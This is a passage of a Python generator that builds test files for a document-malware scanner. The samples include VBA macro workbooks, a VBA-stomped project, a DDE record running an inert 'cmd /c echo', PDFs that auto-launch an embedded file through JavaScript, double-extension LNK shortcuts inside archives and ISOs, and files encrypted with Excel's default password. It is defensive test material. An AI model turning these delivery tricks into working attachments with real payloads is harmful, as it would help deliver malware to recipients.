    for idx, (name, typ, data) in enumerate(ents):
        e = bytearray(128)
        nb = name.encode("utf-16-le") + b"\x00\x00"
        e[0:len(nb)] = nb
        struct.pack_into("<H", e, 64, len(nb))
        e[66], e[67] = typ, 1                                   # type, black
        struct.pack_into("<i", e, 68, -1)                       # left
        struct.pack_into("<i", e, 72, idx + 1 if 0 < idx < len(ents) - 1 else -1)  # right
        struct.pack_into("<i", e, 76, 1 if idx == 0 and len(ents) > 1 else -1)     # child
        if typ == 5:
            struct.pack_into("<i", e, 116, -2)
        else:
            d = data + b"\x00" * max(0, 4097 - len(data))
            size = len(d)
            d += b"\x00" * ((-len(d)) % SEC)
            n = len(d) // SEC
            for s in range(sec, sec + n - 1):
                fat[s] = s + 1
            fat[sec + n - 1] = ENDOFCHAIN
            struct.pack_into("<i", e, 116, sec)
            struct.pack_into("<I", e, 120, size)
            body += d
            sec += n
        dirs += bytes(e)
    assert sec <= 128, "too many sectors for one FAT sector"
    dirs += b"\x00" * (ndir * SEC - len(dirs))
    h = bytearray(512)
    h[0:8] = bytes([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1])
    struct.pack_into("<HHHHH", h, 24, 0x3E, 3, 0xFFFE, 9, 6)
    struct.pack_into("<I", h, 44, 1)      # one FAT sector
    struct.pack_into("<i", h, 48, 1)      # first directory sector
    struct.pack_into("<I", h, 56, 4096)   # mini stream cutoff
    struct.pack_into("<i", h, 60, -2)
    struct.pack_into("<i", h, 68, -2)
    for i in range(109):
        struct.pack_into("<I", h, 76 + i * 4, 0 if i == 0 else FREESECT)
    fatsec = b"".join(struct.pack("<I", x & 0xFFFFFFFF) for x in fat)
    return bytes(h) + fatsec + dirs + body

def vba_module(src, pcode_len):
    """Module stream: pcode_len bytes standing in for compiled p-code, then the source
    (Windows-1251, as Cyrillic Office stores it) in one MS-OVBA chunk."""
    return b"\xAA" * pcode_len + ovba_container(src.replace("\n", "\r\n").encode("cp1251"))

def ovba_multi(text: bytes) -> bytes:
    """MS-OVBA container with several uncompressed chunks (4096 bytes each, the last shorter)."""
    out = b"\x01"
    for i in range(0, len(text), 4096):
        part = text[i:i + 4096]
        out += struct.pack("<H", ((len(part) - 1) & 0x0FFF) | 0x3000) + part
    return out

def vba_identifiers(names):
    """_VBA_PROJECT stand-in: an identifier table (length-prefixed ASCII names)."""
    return b"\xCC\x61\xFF\xFF" + b"".join(bytes([len(n), 0]) + n.encode() for n in names)

SHEET_ATTRS = ('Attribute VB_Name = "{0}"\n'
               'Attribute VB_Base = "0{{00020820-0000-0000-C000-000000000046}}"\n'
               'Attribute VB_GlobalNameSpace = False\nAttribute VB_Creatable = False\n'
               'Attribute VB_PredeclaredId = True\nAttribute VB_Exposed = True\n'
               'Attribute VB_TemplateDerived = False\nAttribute VB_Customizable = True\n')
BOOK_ATTRS = SHEET_ATTRS.replace("00020820", "00020819")

PIKE_CODE = '''Function GetColumnName(colNum As Integer) As String
            Dim d As Integer
            Dim m As Integer
            Dim name As String
            d = colNum
            name = ""
            Do While (d > 0)
                m = (d - 1) Mod 26
                name = Chr(65 + m) + name
                d = Int((d - m) / 26)
            Loop
            GetColumnName = name
        End Function

Private Sub Workbook_Open()

  Application.ScreenUpdating = False
  Dim sName As String
  Dim sFound As Boolean
  sName = "Настройки"
  sFound = False

  On Error Resume Next
        ActiveWorkbook.Sheets(sName).Select
        If Err = 0 Then sFound = True
  On Error GoTo 0

    If sFound <> False Then
            Dim i As Long, n As Long
            Dim rangeName   As String
            Dim rangeSheet  As String
            Dim rangeTop    As Long
            Dim rangeLeft   As Integer
            Dim rangeBottom As Long
            Dim rangeRight  As Integer
            i = 2
            Do While Cells(i, 1) <> ""
               Sheets(sName).Select
               rangeName = Cells(i, 1) + "_X"
               rangeSheet = Cells(i, 2)
               rangeTable = Cells(i, 3)
               rangeTableSheet = Cells(i, 4)

               rangeTop = Cells(i, 5)
               rangeLeft = Cells(i, 6)
               rangeBottom = Cells(i, 7)
               rangeRight = Cells(i, 8)
               If (rangeTop > 0) Then

                 Sheets(rangeSheet).Select
                 ActiveWorkbook.Names.Add name:=rangeName, RefersToR1C1:=Range(Cells(rangeTop, GetColumnName(rangeLeft)), Cells(rangeBottom, GetColumnName(rangeRight)))
                 ActiveWorkbook.Names(rangeName).Comment = "ReCreate"
                 Application.ScreenUpdating = True

                 Dim pt As PivotTable
                 Set pc = ThisWorkbook.PivotCaches.Create(xlDatabase, SourceData:=rangeName)
                 Set pt = ThisWorkbook.Worksheets(rangeTableSheet).PivotTables(rangeTable)
                 pt.ChangePivotCache (pc)
                 pt.RefreshTable
               End If
               i = i + 1
             Loop
             Sheets("Таблица").Select
             ThisWorkbook.Sheets("Таблица").Range("D2").Value = Now

    End If
End Sub
'''

RPT_REFRESH = '''Attribute VB_Name = "Module1"

Sub RptRefresh()

  ThisWorkbook.Worksheets("Таблица").PivotTables("ТаблицаБаланс").RefreshTable
  Sheets("Таблица").Select
  ThisWorkbook.Sheets("Таблица").Range("D2").Value = Now
End Sub
'''

RECORDED = '''Attribute VB_Name = "Module1"
Sub Macros1()
Attribute Macros1.VB_Description = "Макрос записан 25.01.2005"
Attribute Macros1.VB_ProcData.VB_Invoke_Func = " \\n14"
'
' Macros1 Макрос
' Макрос записан 25.01.2005
'
    ThisWorkbook.Sheets("Table").Range("C3").Value = Now
    Sheets("Table").Select
    Range("C11").Select
    ActiveSheet.PivotTables("СводнаяТаблица1").PivotCache.Refresh
End Sub
'''

def xls_with_vba(name, modules, identifiers):
    """Legacy .xls: Workbook stream (BIFF8 BOF/EOF) + module streams + _VBA_PROJECT."""
    bof = struct.pack("<HH", 0x0809, 16) + struct.pack("<HHHHII", 0x0600, 0x0005, 0, 0, 0, 0)
    eof = struct.pack("<HH", 0x000A, 0)
    streams = [("Workbook", bof + eof)] + modules + [("_VBA_PROJECT", vba_identifiers(identifiers))]
    open(os.path.join(OUT, name), "wb").write(build_cfb_multi(streams))
    return name

def gen_vba_projects():
    out = []
    sheets = [("Sheet%d" % k, vba_module(SHEET_ATTRS.format("Лист%d" % k), 800)) for k in (1, 2, 3)]
    book_pike = ("ThisWorkbook", vba_module(BOOK_ATTRS.format("ЭтаКнига") + PIKE_CODE, 2600))
    book_empty = ("ThisWorkbook", vba_module(BOOK_ATTRS.format("ЭтаКнига"), 1100))
    base_ids = ["ЭтаКнига", "Лист1", "Лист2", "Лист3", "Workbook", "Worksheet"]

    # 21. Business report: Workbook_Open refreshes PivotTables (real false alert) -> MEDIUM
    out.append(xls_with_vba("macro_pike_report.xls", [book_pike] + sheets,
                            base_ids + ["Workbook_Open", "GetColumnName", "colNum", "rangeName"]))
    # 22. The same report received by mail (+ a module with a plain refresh procedure), xlsm -> MEDIUM
    write_xlsx("macro_pike_mail.xlsm", sheet_cells='<c r="A1"><v>1</v></c>')
    with zipfile.ZipFile(os.path.join(OUT, "macro_pike_mail.xlsm"), "a") as z:
        z.writestr("xl/vbaProject.bin", build_cfb_multi(
            [("Module1", vba_module(RPT_REFRESH, 700)), book_pike] + sheets[:1]
            + [("_VBA_PROJECT", vba_identifiers(base_ids + ["Module1", "RptRefresh", "Workbook_Open"]))]))
    out.append("macro_pike_mail.xlsm")
    # 23. Recorded macro (PivotCache.Refresh), no auto-run -> MEDIUM (it is real code)
    out.append(xls_with_vba("macro_recorded.xls", sheets[:2] + [("Module1", vba_module(RECORDED, 900)), book_empty],
                            base_ids + ["Module1", "Macros1"]))
    # 24. Only empty sheet modules (Excel keeps a VBA project with no code) -> no finding (INFO)
    out.append(xls_with_vba("macro_empty_modules.xls", [book_empty] + sheets[:1], base_ids))
    # 25. A deleted macro: empty modules, but the identifier table still names Workbook_Open -> INFO
    out.append(xls_with_vba("macro_deleted.xls", [book_empty] + sheets,
                            base_ids + ["Module1", "Workbook_Open", "SendKeys"]))
    # 26. VBA stomping (synthetic): no source, sizeable p-code, Workbook_Open in the table -> MACRO_STOMPED
    out.append(xls_with_vba("macro_stomped.xls",
                            [("ThisWorkbook", vba_module(BOOK_ATTRS.format("ЭтаКнига"), 3600))] + sheets[:1],
                            base_ids + ["Workbook_Open"]))
    # 27. The dangerous call deep in a long module: ~5 KB of harmless code first, then an
    #     inert "Shell" string. YARA "matches" only tries the first 4 KB of a string, so
    #     the policy must see it through docscan.vba_lines -> HIGH (MACRO_SUSPICIOUS).
    filler = "".join("Sub Fill%03d()\n    Range(\"A%d\").Value = %d\nEnd Sub\n" % (k, k + 1, k)
                     for k in range(120))
    deep = ('Attribute VB_Name = "Module1"\n' + filler +
            'Sub Workbook_Open()\n    Dim s As String\n    s = "Shell"\n    \' inert test - no execution\nEnd Sub\n')
    src = deep.replace("\n", "\r\n").encode("cp1251")
    assert len(src) > 5000
    write_docx("macro_deep_shell.docm", {"word/vbaProject.bin": build_cfb_multi(
        [("Module1", b"\xAA" * 900 + ovba_multi(src)),
         ("_VBA_PROJECT", vba_identifiers(["Module1", "Workbook_Open", "Fill000"]))])})
    out.append("macro_deep_shell.docm")
    return out

# ---------- false-positive regressions and encrypted documents ----------
def gen_fp_regressions():
    out = []
    # 28. An RTF document ABOUT RTF: its text mentions \objupdate, written as escaped text "\\objupdate"
    #     (like the RTF specification). Not a control word -> INFO, and disarm must not touch it.
    open(os.path.join(OUT, "rtf_text_objupdate.rtf"), "w").write(
        "{\\rtf1\\ansi {\\b Control words}\\par The control word \\\\objupdate forces an update of an object."
        "\\par {\\\\objupdate } is described in section 12.\\par}")
    out.append("rtf_text_objupdate.rtf")
    # 29. A chart linked to a LOCAL workbook (external oleObject, file:///C:\...) - ordinary linked
    #     data, not a remote object -> INFO
    write_docx("external_ole_local.docx", {"word/_rels/document.xml.rels": rels([
        ("oleObject", "file:///C:\\Users\\user\\Documents\\chart-data.xlsx", "External")])})
    out.append("external_ole_local.docx")
    # 30. Password-encrypted OOXML: a CFB with EncryptionInfo + EncryptedPackage (dummy content - the
    #     encrypted bytes cannot be inspected anyway). .docx -> INFO (ENCRYPTED);
    #     .xlsm -> MEDIUM (ENCRYPTED_MACRO: a macro-enabled name, the macro cannot be checked)
    enc = build_cfb_multi([("EncryptionInfo", b"\x04\x00\x04\x00\x40\x00\x00\x00" + bytes(200)),
                           ("EncryptedPackage", struct.pack("<Q", 4096) + bytes(4096))])
    for name in ("encrypted.docx", "encrypted_macro.xlsm"):
        open(os.path.join(OUT, name), "wb").write(enc)
        out.append(name)
    return out

# ---------- plain ZIP archives (phishing attachments) ----------
def write_zip(name, members, encrypted=False):
    """members: {name: bytes}. encrypted=True sets the 'encrypted' flag (bit 0) in every local and central
    header - what the scanner looks at; the content itself stays plain (the test needs only the flag)."""
    p = os.path.join(OUT, name)
    with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
        for n, data in members.items():
            z.writestr(n, data)
    if encrypted:
        b = bytearray(open(p, "rb").read())
        for sig, off in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
            i = b.find(sig)
            while i >= 0:
                b[i + off] |= 0x01
                i = b.find(sig, i + 4)
        open(p, "wb").write(bytes(b))
    return name

def iso9660(files):
    """Minimal ISO 9660 image: sectors 0-15 empty, primary volume descriptor (16), terminator (17), root
    directory (18), file data from sector 19. Enough for the scanner (no path table)."""
    bs = 2048
    def rec(lba, size, name, is_dir):
        n = len(name)
        r = struct.pack("<BB", 0, 0) + struct.pack("<I", lba) + struct.pack(">I", lba) + \
            struct.pack("<I", size) + struct.pack(">I", size) + bytes(7) + bytes([2 if is_dir else 0, 0, 0]) + \
            struct.pack("<H", 1) + struct.pack(">H", 1) + bytes([n]) + name
        if len(r) % 2:
            r += b"\0"
        return bytes([len(r)]) + r[1:]
    lba = 19
    entries, blobs = [], b""
    for name, data in files.items():
        entries.append(rec(lba, len(data), name.encode() + b";1", False))
        sec = (len(data) + bs - 1) // bs
        blobs += data + bytes(sec * bs - len(data))
        lba += sec
    root = rec(18, bs, b"\0", True) + rec(18, bs, b"\1", True) + b"".join(entries)
    root += bytes(bs - len(root))
    pvd = bytearray(bs)
    pvd[0:6] = b"\x01CD001"
    pvd[6] = 1
    pvd[128:132] = struct.pack("<H", bs) + struct.pack(">H", bs)
    pvd[156:156 + 34] = rec(18, bs, b"\0", True)
    term = b"\xffCD001\x01" + bytes(bs - 7)
    return bytes(16 * bs) + bytes(pvd) + term + root + blobs



# Excel's built-in default password: a workbook "encrypted" with it opens without a prompt (public, not a secret)
EXCEL_DEFAULT_PW = "Velvet" + "Sweatshop"

def xls_rc4_cryptoapi(records_after, password=EXCEL_DEFAULT_PW, salt=bytes(range(16)), verifier=b"DocScanVerifier!"):
    """BIFF8 Workbook stream: BOF + FILEPASS (RC4 CryptoAPI 4.2, SHA-1, 128-bit) + records_after encrypted the way
    Excel does it (record bodies, keystream by stream offset, re-keyed every 1024 bytes; BOUNDSHEET position clear)."""
    import hashlib
    def rc4(key):
        s, j = list(range(256)), 0
        for i in range(256):
            j = (j + s[i] + key[i % len(key)]) & 255
            s[i], s[j] = s[j], s[i]
        i = j = 0
        while True:
            i = (i + 1) & 255
            j = (j + s[i]) & 255
            s[i], s[j] = s[j], s[i]
            yield s[(s[i] + s[j]) & 255]
    pw = password.encode("utf-16-le")
    h0 = hashlib.sha1(salt + pw).digest()
    key = lambda b: hashlib.sha1(h0 + struct.pack("<I", b)).digest()[:16]
    ks = rc4(key(0))
    enc_ver = bytes(c ^ next(ks) for c in verifier)
    enc_hash = bytes(c ^ next(ks) for c in hashlib.sha1(verifier).digest())
    csp = "\0".encode("utf-16-le")
    header = struct.pack("<IIIIIIII", 0x24, 0, 0x6801, 0x8004, 128, 1, 0, 0) + csp
    fp_body = struct.pack("<HHHII", 1, 4, 2, 0x24, len(header)) + header + \
        struct.pack("<I", 16) + salt + enc_ver + struct.pack("<I", 20) + enc_hash
    bof = struct.pack("<HH", 0x0809, 16) + struct.pack("<HHHHII", 0x0600, 0x0005, 0, 0, 0, 0)
    stream = bytearray(bof + struct.pack("<HH", 0x002F, len(fp_body)) + fp_body)
    for t, body in records_after:
        stream += struct.pack("<HH", t, len(body))
        start = len(stream)
        out = bytearray(body)
        skip = 4 if t == 0x0085 else 0
        for k in range(skip, len(out)):
            pos = start + k
            g = rc4(key(pos // 1024))
            for _ in range(pos % 1024):
                next(g)
            out[k] ^= next(g)
        stream += out
    return bytes(stream)



def ooxml_agile(package, password=EXCEL_DEFAULT_PW):
    """ECMA-376 Agile encryption (AES-256-CBC, SHA-512, spinCount 100000) of an OOXML package into a CFB with
    EncryptionInfo + EncryptedPackage, as Excel writes it (no data-integrity HMAC check needed to open it)."""
    import hashlib, base64
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    def aes(key, iv, data):
        e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        return e.update(data) + e.finalize()
    kd_salt, ke_salt = bytes(range(16, 32)), bytes(range(32, 48))
    secret, vin = bytes(range(64, 96)), bytes(range(96, 112))
    h = hashlib.sha512(ke_salt + password.encode("utf-16-le")).digest()
    for i in range(100000):
        h = hashlib.sha512(struct.pack("<I", i) + h).digest()
    key = lambda bk: hashlib.sha512(h + bk).digest()[:32]
    evhi = aes(key(bytes.fromhex("fea7d2763b4b9e79")), ke_salt, vin)
    evhv = aes(key(bytes.fromhex("d7aa0f6d3061344e")), ke_salt, hashlib.sha512(vin).digest())
    ekv = aes(key(bytes.fromhex("146e0be7abacd0d6")), ke_salt, secret)
    pkg = struct.pack("<Q", len(package))
    for seg, off in enumerate(range(0, len(package), 4096)):
        chunk = package[off:off + 4096]
        chunk += bytes((-len(chunk)) % 16)
        iv = hashlib.sha512(kd_salt + struct.pack("<I", seg)).digest()[:16]
        pkg += aes(secret, iv, chunk)
    while len(pkg) < 4104:  # past the mini-stream cutoff, still 8 + 16 * k bytes (ciphertext blocks)
        pkg += bytes(16)
    b = lambda x: base64.b64encode(x).decode()
    xml = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\r\n'
           '<encryption xmlns="http://schemas.microsoft.com/office/2006/encryption" '
           'xmlns:p="http://schemas.microsoft.com/office/2006/keyEncryptor/password">'
           '<keyData saltSize="16" blockSize="16" keyBits="256" hashSize="64" cipherAlgorithm="AES" '
           'cipherChaining="ChainingModeCBC" hashAlgorithm="SHA512" saltValue="%s"/>'
           '<dataIntegrity encryptedHmacKey="%s" encryptedHmacValue="%s"/>'
           '<keyEncryptors><keyEncryptor uri="http://schemas.microsoft.com/office/2006/keyEncryptor/password">'
           '<p:encryptedKey spinCount="100000" saltSize="16" blockSize="16" keyBits="256" hashSize="64" '
           'cipherAlgorithm="AES" cipherChaining="ChainingModeCBC" hashAlgorithm="SHA512" saltValue="%s" '
           'encryptedVerifierHashInput="%s" encryptedVerifierHashValue="%s" encryptedKeyValue="%s"/>'
           '</keyEncryptor></keyEncryptors></encryption>'
           % (b(kd_salt), b(bytes(64)), b(bytes(64)), b(ke_salt), b(evhi), b(evhv), b(ekv)))
    info = struct.pack("<HHI", 4, 4, 0x40) + xml.encode()
    info += b" " * max(0, 4100 - len(info))  # past the mini-stream cutoff without NUL padding (XML allows spaces)
    return build_cfb_multi([("EncryptionInfo", info), ("EncryptedPackage", pkg)])

def gen_encrypted():
    """Encrypted documents that open without a password, made by independent tools where possible:
    PDF - PyMuPDF (empty user password: RC4-128, AES-128, AES-256; one with a user password);
    xlsx - Agile (above; checked against msoffcrypto), xls - RC4 CryptoAPI (above; key checked against msoffcrypto),
    both with Excel's default password VelvetSweatshop."""
    out = []
    vp = b"cmd\x03/c echo DocScan test"
    wb = xls_rc4_cryptoapi([(0x01AE, struct.pack("<HH", 1, len(vp)) + b"\x00" + vp), (0x000A, b"")])
    open(os.path.join(OUT, "encrypted_default_dde.xls"), "wb").write(build_cfb(wb, "Workbook"))
    out.append("encrypted_default_dde.xls")
    try:
        src = open(os.path.join(OUT, "excel_dde_formula.xlsx"), "rb").read()
        open(os.path.join(OUT, "encrypted_default_dde.xlsx"), "wb").write(ooxml_agile(src))
        out.append("encrypted_default_dde.xlsx")
    except Exception as e:
        print("skip encrypted xlsx (cryptography):", e)
    try:
        import fitz
        js = b"var n = 'invoice.pdf'; this.exportDataObject({cName: n, nLaunch: 2});"
        data = zlib.compress(js)
        def pdf_doc(objs):
            b = b"%PDF-1.7\n"
            for num, body in objs:
                b += b"%d 0 obj\n" % num + body + b"\nendobj\n"
            return b + b"trailer\n<</Root 1 0 R>>\n%%EOF\n"
        base = pdf_doc([(1, b"<</Type/Catalog/Pages 2 0 R/OpenAction 4 0 R>>"), (2, b"<</Type/Pages/Kids[3 0 R]/Count 1>>"),
                        (3, b"<</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]>>"), (4, b"<</S/JavaScript/JS 5 0 R>>"),
                        (5, b"<</Filter/FlateDecode/Length %d>>\nstream\n" % len(data) + data + b"\nendstream")])
        strjs = pdf_doc([(1, b"<</Type/Catalog/Pages 2 0 R/OpenAction<</S/JavaScript/JS(this.exportDataObject\\({cName: 'x', nLaunch: 2}\\);)>>>>"),
                         (2, b"<</Type/Pages/Kids[3 0 R]/Count 1>>"), (3, b"<</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]>>")])
        for name, src, enc, upw in [("pdf_enc_rc4.pdf", strjs, fitz.PDF_ENCRYPT_RC4_128, ""),
                                    ("pdf_enc_aes128.pdf", base, fitz.PDF_ENCRYPT_AES_128, ""),
                                    ("pdf_enc_aes256.pdf", base, fitz.PDF_ENCRYPT_AES_256, ""),
                                    ("pdf_enc_userpw.pdf", base, fitz.PDF_ENCRYPT_AES_256, "secret")]:
            d = fitz.open("pdf", src)
            d.save(os.path.join(OUT, name), encryption=enc, owner_pw="owner-pass", user_pw=upw, permissions=-1)
            out.append(name)
    except Exception as e:
        print("skip encrypted PDFs (PyMuPDF):", e)
    return out

def rar7z_pack(tool, name, files, args=()):
    """files {name: bytes} -> OUT/name made by `rar` (RAR 5) or `7z`; None when the tool is missing."""
    import shutil, subprocess, tempfile
    exe = shutil.which(tool)
    if exe is None:
        print("skip %s (no %s)" % (name, tool))
        return None
    dst = os.path.join(OUT, name)
    if os.path.exists(dst):
        os.remove(dst)
    with tempfile.TemporaryDirectory() as td:
        for fn, data in files.items():
            open(os.path.join(td, fn), "wb").write(data)
        cmd = [exe, "a", "-idq", "-ma5", "-ep1"] if tool == "rar" else [exe, "a", "-bd", "-bso0"]
        subprocess.run(cmd + list(args) + [dst] + [os.path.join(td, fn) for fn in files], check=True, cwd=td)
    return name

def gen_rar7z(phish, docm, report, readme, lnk):
    out = []
    for r in [rar7z_pack("rar", "archive_lnk.rar", phish),
              rar7z_pack("7z", "archive_docm.7z", {"Rakhunok_2026.docm": docm, "readme.txt": readme}, ["-m0=lzma2"]),
              rar7z_pack("7z", "archive_clean.7z", {"report.xls": report, "readme.txt": readme}),
              rar7z_pack("rar", "archive_encrypted.rar", {"documents.txt": readme}, ["-hpinfected"])]:
        if r:
            out.append(r)
    inner = rar7z_pack("7z", "_inner.7z", {"Invoice_2026.pdf.lnk": lnk})
    if inner:
        p = os.path.join(OUT, inner)
        data = open(p, "rb").read()
        os.remove(p)
        out.append(write_zip("archive_nested_7z.zip", {"documents.7z": data, "readme.txt": readme}))
    return out

def gen_archives():
    out = []
    gen = OUT
    docm = open(os.path.join(gen, "macro_suspicious.docm"), "rb").read()
    lnk = open(os.path.join(gen, "lnk_lolbin.lnk"), "rb").read()
    report = open(os.path.join(gen, "macro_pike_report.xls"), "rb").read()
    readme = b"Invoice documents. DocScan benign test archive.\r\n"
    # 31. an attachment archive with a macro document that runs programs -> HIGH, quarantine of the archive
    out.append(write_zip("archive_docm.zip", {"Rakhunok_2026.docm": docm, "readme.txt": readme}))
    # 32. a shortcut with a double extension inside an archive (classic phishing) -> HIGH (ARCHIVE_SCRIPT)
    out.append(write_zip("archive_lnk.zip", {"Invoice_2026.pdf.lnk": lnk}))
    # 32b. the same shortcut one level deeper (a zip inside the zip) -> HIGH: nested archives are opened
    inner = io.BytesIO()
    with zipfile.ZipFile(inner, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("Invoice_2026.pdf.lnk", lnk)
    out.append(write_zip("archive_nested.zip", {"documents.zip": inner.getvalue(), "readme.txt": readme}))
    # 32c. ISO 9660 images: a shortcut + a macro document -> HIGH (quarantine of the image); a clean one
    open(os.path.join(gen, "image_lnk.iso"), "wb").write(iso9660({"INVOICE_2026.PDF.LNK": lnk, "RAKHUNOK.DOCM": docm}))
    out.append("image_lnk.iso")
    open(os.path.join(gen, "image_clean.iso"), "wb").write(iso9660({"README.TXT": readme}))
    out.append("image_clean.iso")
    # 32d. RAR and 7z (the module opens them with the vendored libarchive): the same shortcut + macro document in
    # a RAR 5 and in a 7z -> HIGH; a clean 7z -> INFO; a RAR with encrypted headers (no names) -> INFO
    # (ARCHIVE_ENCRYPTED); a 7z inside a zip -> HIGH (nested). Made with the rar / 7z tools; skipped without them.
    out += gen_rar7z({"Invoice_2026.pdf.lnk": lnk, "Rakhunok_2026.docm": docm}, docm, report, readme, lnk)
    # 33. a program inside an archive -> MEDIUM (ARCHIVE_EXECUTABLE); the "exe" is a text stub
    out.append(write_zip("archive_exe.zip", {"setup.exe": b"MZ DocScan inert stub, not a program\r\n", "readme.txt": readme}))
    # 34. an ordinary archive with a business report (PivotTable macro) -> INFO
    out.append(write_zip("archive_clean.zip", {"report.xls": report, "readme.txt": readme}))
    # 35. a password-protected archive -> INFO (ARCHIVE_ENCRYPTED)
    out.append(write_zip("archive_encrypted.zip", {"documents.txt": readme}, encrypted=True))
    # 36. a deliberately malformed archive with a shortcut (scanners give up, the names are still in the
    #     central directory): broken local header + wrong central-directory offset -> HIGH (ARCHIVE_SCRIPT,
    #     ZIP_UNREADABLE), quarantine
    write_zip("archive_broken.zip", {"Invoice_2026.pdf.lnk": lnk})
    p = os.path.join(OUT, "archive_broken.zip")
    b = bytearray(open(p, "rb").read())
    b[0:4] = b"PK\x03\x00"
    e = b.rfind(b"PK\x05\x06")
    struct.pack_into("<I", b, e + 16, struct.unpack("<I", b[e + 16:e + 20])[0] + 7)
    open(p, "wb").write(bytes(b))
    out.append("archive_broken.zip")
    return out

# ---------- minimal LNK ----------
def build_lnk(target, args):
    HEADER_SIZE = 0x4C
    flags = 0x02 | 0x20          # HasLinkInfo | HasArguments (ANSI)
    h = bytearray(HEADER_SIZE)
    struct.pack_into("<I", h, 0, HEADER_SIZE)
    # LinkCLSID 00021401-0000-0000-C000-000000000046
    h[4:20] = bytes([0x01,0x14,0x02,0,0,0,0,0,0xC0,0,0,0,0,0,0,0x46])
    struct.pack_into("<I", h, 0x14, flags)

    # LinkInfo: header(28) + LocalBasePath (ANSI, NUL-terminated)
    path = target.encode("latin-1") + b"\x00"
    lbp_off = 28
    li_size = lbp_off + len(path)
    li = bytearray(li_size)
    struct.pack_into("<I", li, 0, li_size)     # LinkInfoSize
    struct.pack_into("<I", li, 4, 28)          # LinkInfoHeaderSize
    struct.pack_into("<I", li, 8, 1)           # flags: VolumeIDAndLocalBasePath
    struct.pack_into("<I", li, 16, lbp_off)    # LocalBasePathOffset
    li[lbp_off:lbp_off + len(path)] = path

    # StringData: COMMAND_LINE_ARGUMENTS (ANSI): 2-byte char count + chars
    a = args.encode("latin-1")
    sd = struct.pack("<H", len(a)) + a

    return bytes(h) + bytes(li) + sd

if __name__ == "__main__":
    files = gen()
    print("created %d test documents in %s:" % (len(files), OUT))
    for f in files:
        print("  " + f)
